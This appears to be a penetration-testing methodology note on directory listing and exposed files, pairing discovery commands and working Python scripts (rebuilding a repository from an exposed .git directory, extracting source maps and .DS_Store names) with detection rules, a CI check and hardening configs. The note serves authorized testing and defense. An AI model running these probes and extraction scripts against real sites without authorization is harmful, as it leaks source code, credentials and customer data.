# Directory Listing and Exposed Files

Directory listing and exposed files are two halves of the same configuration failure: the server is willing to serve things that were never meant to be public, and — when autoindex is on — it will also tell you their names.

> [!warning] Authorized use only
> Everything in this note is high-volume automated requesting against someone else's infrastructure. Directory brute forcing generates thousands of `404`s, is trivially detectable, and can exhaust connection pools on under-provisioned hosts. Run it only inside a signed engagement with an agreed request rate and testing window. Downloading a `.git` directory or a database backup means you now hold the client's source and possibly their production credentials — handle those artefacts as evidence under the engagement's data-handling terms, and destroy them at close.

---

## Overview

The two failures compound, and it is worth being precise about which one you are reporting.

**Exposed files** is the substantive problem. A `.git` directory, a `config.php.bak`, a `db-dump.sql`, or a `.env` inside the document root hands over source code and credentials. The bug exists whether or not you can see a listing — it just means you have to guess the filename.

**Directory listing** is the amplifier. `Options +Indexes` on Apache or `autoindex on` in nginx turns "you would have to guess" into "here is the complete inventory, with sizes and modification times". On an image folder that is noise. On `/backup/` it is the whole engagement.

This is why the severity of a listing finding is never intrinsic — it is entirely a function of what the directory contains. Report the contents, not the directive. A finding that says "directory listing is enabled on `/uploads/`" is weak; "directory listing on `/db/` exposes `prod-2026-08-14.sql.gz` (412 MB) containing 180,000 bcrypt password hashes and full customer addresses" is the finding.

The parent checklist [[Misconfiguration-Vulnerabilities]] covers this as items 4, 7 and 15 in a paragraph each. This note is the systematic hunt: how the listing gets switched on per server, the taxonomy of artefacts that end up in a web root, the request sequences that find them, and the scripts that turn a `.git` directory or a source map back into readable source.

---

## How It Works

### Where the listing comes from

| Server / stack | Directive | Default | Notes |
| --- | --- | --- | --- |
| Apache httpd | `Options +Indexes` (`mod_autoindex`) | Module enabled on most distributions | Debian/Ubuntu's stock `apache2.conf` ships `Options Indexes FollowSymLinks` for `/var/www/`, which is why so many Debian-based deployments have it on by default. |
| nginx | `autoindex on;` | Off | Almost always switched on deliberately — often "temporarily", during a debugging session, and never reverted. |
| IIS | Directory Browsing feature / `<directoryBrowse enabled="true"/>` in `web.config` | Off | Frequently enabled at the site level to debug a deployment. |
| Apache Tomcat | `listings` init-param on the default servlet | `false` since Tomcat 5 | Still found on repackaged appliances. |
| Python | `python3 -m http.server` | **Always on** | Serves a listing for any directory with no `index.html`. Used constantly as a stop-gap and occasionally left running on a public interface. |
| Node.js | `serve-index` middleware, `http-server` CLI | On for `http-server` | Common in internal tooling that later gets proxied publicly. |
| S3 / object storage | Bucket ACL allowing `s3:ListBucket` to `*` | Off | Not an "index page" but the same class — `GET /?list-type=2` returns the object inventory as XML. |

An important nginx-specific case that is not autoindex at all but produces the same outcome — **alias traversal**:

```nginx
# Vulnerable: `location` has no trailing slash, `alias` does.
location /static {
    alias /var/www/app/static/;
}
```

`GET /static../` resolves server-side to `/var/www/app/static/../`, escaping the intended root. Requesting `/static../.git/HEAD` reads outside the static directory entirely. The fix is a trailing slash on the `location` (`location /static/`), or using `root` instead of `alias`. Test it explicitly whenever you see a static path prefix:

```bash
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' https://target.example/static../
curl -sS https://target.example/static../.git/HEAD
```

### Fingerprinting a listing page

Different servers render listings differently, so the listing itself identifies the stack — useful when `Server:` has been stripped:

| Generator | Distinctive markup |
| --- | --- |
| Apache `mod_autoindex` | `<title>Index of /path</title>` plus a `<table>` with `Name` / `Last modified` / `Size` / `Description` columns and a `?C=N;O=D` sort link |
| nginx `autoindex` | `<title>Index of /path/</title>`, then a bare `<h1>`, `<hr>` and a `<pre>` block of `<a href>` entries |
| IIS directory browsing | `<pre>` listing with uppercase `<A HREF=` tags and `<dir>` markers for folders |
| Python `http.server` | `<title>Directory listing for /path/</title>` |
| Tomcat default servlet | `Directory Listing For /path` |
| Node `serve-index` | `<ul id="files">` with `class="icon icon-directory"` |
| S3 | XML root element `<ListBucketResult` |

### The artefact taxonomy

What actually ends up in a document root, and what each one gives you:

| Class | Examples | What it discloses |
| --- | --- | --- |
| Version control metadata | `.git/`, `.svn/`, `.hg/`, `.bzr/` | Full source history, including secrets deleted in later commits. |
| Editor and shell artefacts | `index.php~`, `.index.php.swp`, `.index.php.un~`, `#index.php#`, `.bash_history` | Raw source (the interpreter does not execute an unknown extension), command history. |
| Deliberate backups | `config.php.bak`, `site.zip`, `www.tar.gz`, `db-2026-08.sql` | Source plus credentials plus, frequently, a full database. |
| Environment and dependency config | `.env`, `docker-compose.yml`, `.npmrc`, `.pypirc`, `application.yml`, `web.config`, `wp-config.php.bak` | Database DSNs, cloud keys, registry tokens, mail credentials. |
| Build and CI leftovers | `Dockerfile`, `.gitlab-ci.yml`, `.github/workflows/`, `Makefile`, `composer.lock`, `package-lock.json` | Internal hostnames, registry URLs, exact dependency versions for [[Dependency-and-SCA-Review]]. |
| Source maps | `app.4f2c1e.js.map` | Complete original front-end source via `sourcesContent`. |
| OS metadata | `.DS_Store`, `Thumbs.db`, `desktop.ini` | Filenames of everything that was in the directory when it was zipped — including files that are still present but unlisted. |
| Key material | `id_rsa`, `server.key`, `*.pem`, `*.p12`, `*.jks` | Direct authentication material. |
| Documentation | `README.md`, `TODO.txt`, `install.php`, `phpinfo.php` | Setup paths, default credentials, environment detail — see [[Debug-and-Error-Leakage]]. |

The `.DS_Store` case deserves a callout because it is under-tested. macOS Finder writes it into any directory a developer browses; it contains the *names* of every sibling file at that moment. So even with listing disabled, a single `.DS_Store` reconstructs the directory index — for that directory and, recursively, for any subdirectory that also has one.

---

## Finding It

### Confirm a listing

```bash
curl -sS https://target.example/uploads/ | head -20
```

```http
GET /uploads/ HTTP/1.1
Host: target.example
User-Agent: curl/8.20.0
Accept: */*

HTTP/1.1 200 OK
Server: nginx/1.24.0
Date: Thu, 20 Aug 2026 10:04:11 GMT
Content-Type: text/html
Transfer-Encoding: chunked
Connection: keep-alive

<html>
<head><title>Index of /uploads/</title></head>
<body>
<h1>Index of /uploads/</h1><hr><pre><a href="../">../</a>
<a href="2019-migration.sql.gz">2019-migration.sql.gz</a>          14-Mar-2019 02:11        412386201
<a href="avatar-cache/">avatar-cache/</a>                          02-Aug-2026 08:19                 -
<a href="config.php.bak">config.php.bak</a>                        14-Mar-2019 02:09             4127
</pre><hr></body>
</html>
```

That single response is three findings. Note the recursion opportunity — `avatar-cache/` is a link, and if the parent lists, the child usually does too.

Sweep for listings across every discovered path in one pass:

```bash
ffuf -u https://target.example/FUZZ/ -w paths.txt \
     -mc 200 -mr '(?i)(index of /|directory listing for|<ul id="files")' -s
```

### Directory and file discovery

All of these are installed on this machine. Pick by what you need, not by habit:

```bash
# Broad first pass, quiet output, no TLS verification against a lab cert
gobuster dir -u https://target.example -w /usr/share/wordlists/dirb/common.txt -k -q -t 20

# gobuster's --discover-backup appends backup extensions to every hit it finds
gobuster dir -u https://target.example -w /usr/share/wordlists/dirb/common.txt --db -k -q

# ffuf with explicit extensions and calibrated filtering
ffuf -u https://target.example/FUZZ -w /usr/share/wordlists/dirb/big.txt \
     -e .php,.bak,.old,.zip,.sql,.txt,.env,.yml -ac -mc 200,301,401,403 -s

# feroxbuster recurses automatically, which is what you want once a listing is found
feroxbuster -u https://target.example --depth 3 -x php,bak,zip,sql --extract-links -q

# dirsearch ships a well-curated default wordlist for this exact class
dirsearch -u https://target.example -e php,bak,old,zip,sql,env --exclude-status 404
```

`-ac` (ffuf's auto-calibration) matters more than the wordlist. Applications that return a `200` SPA shell for every path will otherwise flood you; auto-calibration samples a few random paths first and filters the baseline response automatically.

### Permuting discovered paths into backup names

Brute-forcing a generic wordlist finds generic names. The higher-yield move is to take the paths you have *already confirmed* and permute those, because backups are named after the file they back up:

```bash
#!/usr/bin/env bash
# bakwords.sh — expand confirmed paths into likely backup and editor artefacts
# usage: bakwords.sh confirmed-paths.txt > candidates.txt
while read -r p; do
  base=$(basename "$p")
  dir=$(dirname "$p")
  for ext in bak old orig save tmp copy dist sample swp swo txt inc zip tar.gz sql; do
    echo "${p}.${ext}"
  done
  echo "${p}~"                 # vim/emacs backup
  echo "${dir}/.${base}.swp"   # vim swap file: leading dot, same directory
  echo "${dir}/.${base}.un~"   # vim persistent undo file
  echo "${dir}/#${base}#"      # emacs autosave
  echo "${p}.1"                # logrotate / manual copy
done < "${1:?usage: bakwords.sh confirmed-paths.txt}"
```

```bash
./bakwords.sh confirmed-paths.txt | sort -u > candidates.txt
ffuf -u https://target.example/FUZZ -w candidates.txt -mc 200 -fs 0 -s
```

The reason this works is that an unknown extension is not passed to the interpreter. `index.php` executes; `index.php.bak`, `index.php~` and `.index.php.swp` are served as bytes. Confirm by looking for a `<?php` opening tag in the body rather than trusting the status code.

### Version control metadata

Start with the two cheapest probes:

```bash
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/.git/HEAD
curl -sS https://target.example/.git/config
```

```http
GET /.git/HEAD HTTP/1.1
Host: target.example

HTTP/1.1 200 OK
Content-Type: text/plain
Content-Length: 23

ref: refs/heads/main
```

A `200` with `ref: refs/heads/` is confirmation. `git-dumper` is **not installed on this machine**, so reconstruct with stdlib Python — this walks the commit's tree and writes every loose blob to disk:

```python
#!/usr/bin/env python3
"""git-walk.py — reconstruct a working tree from an HTTP-exposed .git directory.

Handles loose objects, which is the common case on a deployed checkout.
usage: ./git-walk.py https://target.example/.git ./dump
"""
import os, sys, zlib, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/')
OUT  = sys.argv[2] if len(sys.argv) > 2 else 'dump'

def fetch(path):
    try:
        with urllib.request.urlopen(f'{BASE}/{path}', timeout=15) as r:
            return r.read()
    except urllib.error.HTTPError:
        return None

def obj(sha):
    """Return (type, body) for a loose object, or (None, None) if unavailable."""
    raw = fetch(f'objects/{sha[:2]}/{sha[2:]}')
    if raw is None:
        return None, None
    hdr, _, body = zlib.decompress(raw).partition(b'\x00')
    return hdr.split(b' ')[0].decode(), body

def walk_tree(sha, prefix=''):
    kind, body = obj(sha)
    if kind != 'tree':
        return
    i = 0
    while i < len(body):
        sp   = body.index(b' ', i)
        nul  = body.index(b'\x00', sp)
        mode = body[i:sp].decode()
        name = body[sp + 1:nul].decode('utf-8', 'replace')
        ent  = body[nul + 1:nul + 21].hex()
        i    = nul + 21
        path = os.path.join(prefix, name)
        if mode == '40000':                      # subtree
            walk_tree(ent, path)
            continue
        kind, blob = obj(ent)
        if kind == 'blob':
            os.makedirs(os.path.join(OUT, prefix), exist_ok=True)
            with open(os.path.join(OUT, path), 'wb') as fh:
                fh.write(blob)
            print('wrote', path)

head = fetch('HEAD')
if head is None:
    sys.exit('no .git/HEAD — nothing to do')
ref = head.split()[1].decode()                   # b'ref: refs/heads/main'
sha = (fetch(ref) or b'').decode().strip()
if not sha:
    sys.exit(f'{ref} not served loose — try /.git/packed-refs or /.git/logs/HEAD')
kind, commit = obj(sha)
walk_tree(commit.split(b'tree ')[1][:40].decode())
```

Two follow-ups the script deliberately leaves to you:

- **Packed refs.** If `refs/heads/main` returns `404`, the ref is in `/.git/packed-refs`; fetch that and read the SHA out of it. `/.git/logs/HEAD` also lists every commit the deployed checkout ever pointed at, including branches that were rolled back.
- **Packfiles.** If objects are packed rather than loose, fetch `/.git/objects/info/packs` to learn the pack names, then `/.git/objects/pack/pack-<sha>.pack` and `.idx`. With directory listing enabled on `/.git/objects/pack/` this is trivial; without it, `objects/info/packs` is the index you need.

Once you have a repository, the history is the real prize — deleted credentials survive in old commits. That is [[Git-History-Secret-Mining]], and `trufflehog` is installed here for it.

Other VCS layouts: `/.svn/wc.db` (a SQLite database, Subversion 1.7 and later, containing every path in the working copy), `/.svn/entries` (pre-1.7), `/.hg/store/`, `/.bzr/`.

### Source maps

Modern front ends ship minified bundles; many also ship the map that undoes it.

```bash
# Does the bundle point at a map?
curl -sS https://target.example/assets/app.4f2c1e.js | tail -c 200 | grep -o 'sourceMappingURL=.*'
#=> sourceMappingURL=app.4f2c1e.js.map

curl -sS -o app.map https://target.example/assets/app.4f2c1e.js.map
jq -r '.sources[]' app.map | head -40
```

Even when no `sourceMappingURL` comment is present, try appending `.map` — build tools frequently strip the comment while still uploading the file.

```python
#!/usr/bin/env python3
"""unmap.py — write every original source file out of a .js.map"""
import json, os, sys

m = json.load(open(sys.argv[1]))
contents = m.get('sourcesContent') or []
for src, body in zip(m['sources'], contents):
    p = os.path.join('src', src.replace('..', '_').lstrip('/'))
    os.makedirs(os.path.dirname(p) or '.', exist_ok=True)
    with open(p, 'w', encoding='utf-8') as fh:
        fh.write(body or '')
    print(p)
```

What comes out is real, commented, pre-minification source — API routes, feature flags, hard-coded staging hostnames, and occasionally keys. Cross-reference with [[Analyzing-JavaScript-Files]] and [[API-Keys---KeyHacks]].

### `.DS_Store`

```bash
curl -sS -o ds https://target.example/assets/.DS_Store
file ds     #=> Apple Desktop Services Store
```

```python
#!/usr/bin/env python3
"""dsstore-names.py — heuristically pull filenames out of a .DS_Store blob.

Names are stored as a big-endian 32-bit character count followed by UTF-16BE text.
"""
import re, struct, sys

data  = open(sys.argv[1], 'rb').read()
names = set()
i = 0
while i < len(data) - 4:
    n = struct.unpack('>I', data[i:i + 4])[0]
    if 1 <= n <= 255 and i + 4 + n * 2 <= len(data):
        try:
            s = data[i + 4:i + 4 + n * 2].decode('utf-16-be')
        except UnicodeDecodeError:
            i += 1
            continue
        if re.fullmatch(r'[\w.\- ()\[\]&+@,#]{1,255}', s):
            names.add(s)
            i += 4 + n * 2
            continue
    i += 1

for name in sorted(names):
    print(name)
```

Feed the output straight back into `ffuf` as a wordlist for that directory. Then request `.DS_Store` inside each directory you just learned about, and repeat — it recurses.

### Broad sweeps

```bash
nikto -h https://target.example -ssl -output nikto.txt
nuclei -u https://target.example -tags exposure,files,listing,config -silent -nc -duc
```

Verify every automated hit by hand. Scanners routinely flag a `200` SPA shell as an exposed `.env`.

---

## Exploitation

The file is not the finding — what you do with its contents is.

**Source to credentials to access.** A recovered `config.php` or `.env` normally contains a database DSN, a mail credential, an object-storage key, and an application signing secret. Check each for external reachability before assuming it is internal-only; a managed database with a public endpoint turns a disclosure into direct data access. A recovered application signing secret is worse — it lets you forge session cookies and tokens directly, which is [[Weak-Randomness-and-Token-Prediction]] and [[JWT-Authentication-Bypass-via-Weak-Signing-Key]] territory.

**Source to a second vulnerability.** Reading the code converts every subsequent test from black-box to white-box: you can see the exact sanitiser, the exact query construction, the deserialization call. Route this into [[Source-to-Sink-Taint-Tracing]] and the relevant sink taxonomy — [[PHP-Sink-Taxonomy]], [[Node-JS-Sink-Taxonomy]], [[Python-Sink-Taxonomy]], [[Java-Sink-Taxonomy]], [[DotNet-Sink-Taxonomy]].

**Backups to bulk data.** A `.sql` or `.sql.gz` dump is the single highest-impact artefact in this class. Confirm its nature from the first few kilobytes rather than downloading hundreds of megabytes you then have to protect:

```bash
curl -sS -r 0-4096 https://target.example/backup/prod-2026-08-14.sql.gz | gunzip 2>/dev/null | head -40
```

A ranged request is also the polite way to prove impact without exfiltrating a customer database. Say so in the report — "confirmed via a 4 KB range request; the full file was not retrieved" is a much stronger position than having a copy.

**Listing to path knowledge for other attacks.** Filenames from a listing or a `.DS_Store` feed [[Local-File-Inclusion(LFI)]] (absolute paths for the inclusion), [[Web-Cache-Deception]] (static-looking paths the cache will store), and upload-overwrite testing.

**Version control to the deleted secret.** The commit that removed the AWS key is still in the object store. This is why an exposed `.git` outranks an exposed `config.php`: you get every credential the project has ever had, not just the current one.

---

## Impact

| Finding | Typical severity | Reasoning |
| --- | --- | --- |
| Exposed `.git` / `.svn` directory | Critical | Full source and full history, including secrets deleted in later commits. |
| Database dump reachable over HTTP | Critical | Bulk PII and password hashes in a single request. |
| `.env` / `config.php.bak` with live credentials | Critical | Direct authentication material for databases, cloud, and mail. |
| Private key material (`id_rsa`, `*.pem`, `*.jks`) | Critical | Direct authentication; frequently reusable beyond the web tier. |
| Source maps exposing full front-end source | Low to medium | Not a bypass by itself; substantially accelerates every other test, and occasionally contains keys. |
| Editor swap / backup file returning raw source | High | Source disclosure for one file, often the one holding the config. |
| Directory listing over a backup or config directory | High to critical | Inherits the severity of what it indexes. |
| Directory listing over user uploads | Low to medium | Enumerates other users' files; a privacy issue and an IDOR shortcut. |
| Directory listing over static assets only | Informational | Nothing not already reachable. |
| `.DS_Store` disclosure | Low | No content, but reconstructs the index that listing would have given. |
| nginx alias traversal | High | Arbitrary read outside the intended static root. |

Grade the contents. See [[Informational-Only-Issues]] before writing a listing on `/img/` up as anything but informational.

---

## Detection

This is one of the most detectable attack classes on the web, because almost none of the requests have a legitimate source.

- **Alert on the first VCS metadata request.** No browser, crawler, or monitoring agent ever requests `/.git/HEAD`, `/.git/config`, `/.svn/wc.db`, or `/.hg/store/`. One request is enough to alert. Same for `/.env`, `/.aws/credentials`, and `/id_rsa`.
- **Alert on backup-extension probing.** Requests for paths ending `.bak`, `.old`, `.orig`, `.swp`, `.un~`, `~`, `#...#`, `.sql`, or `.tar.gz` are a near-zero-false-positive signal.
- **Rate-based detection for brute forcing.** Alert on `404` count per source per minute rather than on any single path. Directory brute forcing produces hundreds to thousands of `404`s in wordlist order from one source; a legitimate user produces almost none. Track `404` *ratio* too — a scanner's ratio approaches 1.0.
- **Tool fingerprints, with a caveat.** `gobuster` sends `gobuster/<version>` unless `--random-agent` is used; `nikto`, `nuclei`, `feroxbuster` and `dirsearch` have their own defaults. These catch lazy scanning only — absence of the string proves nothing, so never make it your primary rule.
- **Response-size anomaly on `2xx`.** A `200` for a path that is not in the route table, with a body over a few megabytes, is an artefact download. Alert on egress volume from static paths.
- **`.DS_Store` and `.map` requests** from a non-browser client are reconnaissance; from a browser they may be a genuine devtools session, so key this one on User-Agent and on whether a devtools context is plausible.
- **Positive assertions in CI**, which is the control that actually prevents the finding rather than watching it happen:

```bash
#!/usr/bin/env bash
# ci-exposure-check.sh — fail the build if the deployed artefact exposes anything
set -uo pipefail
base="${1:?usage: ci-exposure-check.sh https://staging.target.example}"
fail=0

for p in .git/HEAD .git/config .svn/wc.db .env .DS_Store config.php.bak \
         index.php~ docker-compose.yml backup.zip .npmrc; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "${base}/${p}")
  if [ "$code" != "404" ] && [ "$code" != "403" ]; then
    echo "FAIL ${p} -> ${code}"; fail=1
  fi
done

# Directory listing must not be reachable anywhere we know about
for d in / /assets/ /uploads/ /static/; do
  if curl -sS "${base}${d}" | grep -qiE 'index of /|directory listing for'; then
    echo "FAIL listing enabled at ${d}"; fail=1
  fi
done

exit "$fail"
```

Run it against staging on every deploy. A regression then fails the pipeline instead of surfacing in the next penetration test.

---

## Remediation

1. **Deploy from a build artefact, never from a working copy.** This is the root fix and it removes the entire top half of the impact table at once: no `.git`, no `.svn`, no editor swap files, no in-place edits on a live server, no `node_modules` full of test fixtures. Everything else below is defence in depth for when this fails.
2. **Turn autoindex off globally, then re-enable per directory if ever genuinely needed.**

```nginx
# nginx — off is the default; state it so an override is visible in review
autoindex off;

# Deny dotfile directories, but keep /.well-known/ working for ACME
location ~ /\.(?!well-known).* {
    deny all;
    access_log off;
    log_not_found off;
}
```

```apache
# Apache httpd
<Directory /var/www/html>
    Options -Indexes
</Directory>

<DirectoryMatch "/\.(git|svn|hg|bzr)">
    Require all denied
</DirectoryMatch>

<FilesMatch "(\.(bak|old|orig|save|swp|swo|un~|tmp|inc|sql|env)|~|^#.*#)$">
    Require all denied
</FilesMatch>
```

3. **Fix the nginx alias pattern.** Give the `location` a trailing slash to match the `alias`, or use `root` instead:

```nginx
location /static/ {
    alias /var/www/app/static/;
}
```

4. **Allowlist the extensions the server will serve**, rather than denying a list of bad ones. Denylists always miss an editor you have not heard of; an allowlist of `html|css|js|png|jpg|svg|woff2|json` cannot.
5. **Serve static assets from a dedicated root** containing only the assets — physically separate from application source, config, and uploads, so a traversal or misconfiguration cannot reach anything sensitive.
6. **Handle source maps deliberately.** Either do not generate them for production builds, or generate them, upload them to your error-tracking service, and delete them from the public origin as a build step. A map behind authentication is fine; a map on the CDN is your source code.
7. **Store uploads outside the document root** and serve them through an authorising handler that sets an explicit `Content-Type`, `Content-Disposition: attachment`, and `X-Content-Type-Options: nosniff` — see [[File-Upload-Vulnerabilities]] and [[X-Content-Type-Options-and-Sniffing]].
8. **Never put backups in a web-served path.** Backups belong in object storage with no public policy, or on a separate host entirely. If a backup must transit a web root, it should exist there for seconds under a random name, not indefinitely under a predictable one.
9. **Rotate anything that was exposed.** Once `.env` has been served publicly, every credential in it is compromised regardless of how briefly. Deleting the file is not remediation; rotation is.
10. **Keep the CI assertion.** Point 1 fails eventually — a hotfix gets edited in place, a base image changes. The automated check is what catches it.

---

## References

- [Apache httpd — `mod_autoindex`](https://httpd.apache.org/docs/2.4/mod/mod_autoindex.html) — the `Options Indexes` directive and its options.
- [nginx — `ngx_http_autoindex_module`](https://nginx.org/en/docs/http/ngx_http_autoindex_module.html) — `autoindex` directive and default.
- [nginx — `alias` directive](https://nginx.org/en/docs/http/ngx_http_core_module.html#alias) — the trailing-slash semantics behind alias traversal.
- [Git — Internals: Git Objects](https://git-scm.com/book/en/v2/Git-Internals-Git-Objects) — the loose-object format the reconstruction script parses.
- [Source Map format specification (TC39)](https://tc39.es/ecma426/) — `sources` and `sourcesContent` fields.
- [OWASP Web Security Testing Guide — Review Old Backup and Unreferenced Files for Sensitive Information](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information) — WSTG-CONF-04.
- [OWASP Top 10 — A05:2021 Security Misconfiguration](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)
- [ffuf](https://github.com/ffuf/ffuf) · [feroxbuster](https://github.com/epi052/feroxbuster) · [gobuster](https://github.com/OJ/gobuster) · [dirsearch](https://github.com/maurosoria/dirsearch) · [trufflehog](https://github.com/trufflesecurity/trufflehog)

---

## Related

- [[Misconfiguration-Vulnerabilities]] — the parent checklist; this note is items 4, 7 and 15 in depth.
- [[Cross-Domain-Policy-Files]] — another legacy artefact found on the same unmaintained document roots.
- [[Debug-and-Error-Leakage]] — the other half of information disclosure, from error paths rather than files.
- [[Git-History-Secret-Mining]] — what to do once you have reconstructed a repository.
- [[Analyzing-JavaScript-Files]] — mining recovered bundles and source maps for endpoints and secrets.
- [[API-Keys---KeyHacks]] — validating credentials found in recovered configuration.
- [[Source-to-Sink-Taint-Tracing]] — turning recovered source into targeted vulnerability discovery.
- [[Source-Code-Review-Methodology]] — the structured review that follows a source disclosure.
- [[Dependency-and-SCA-Review]] — using recovered lockfiles to find vulnerable components.
- [[File-Upload-Vulnerabilities]] — why an upload directory inside the web root is the same problem from the other direction.
- [[X-Content-Type-Options-and-Sniffing]] — stopping recovered or uploaded content being rendered as HTML.
- [[Local-File-Inclusion(LFI)]] — where filenames from a listing become inclusion targets.
- [[Web-Cache-Deception]] — static-looking paths a cache will store.
- [[Weak-Randomness-and-Token-Prediction]] — forging tokens with a signing secret recovered from configuration.
- [[Informational-Only-Issues]] — grading a listing on a static asset folder honestly.
- nuclei — template-driven sweeps for this artefact class.
- [[Crypto-and-Configuration/Readme|Cryptography & Configuration]] — parent module hub.
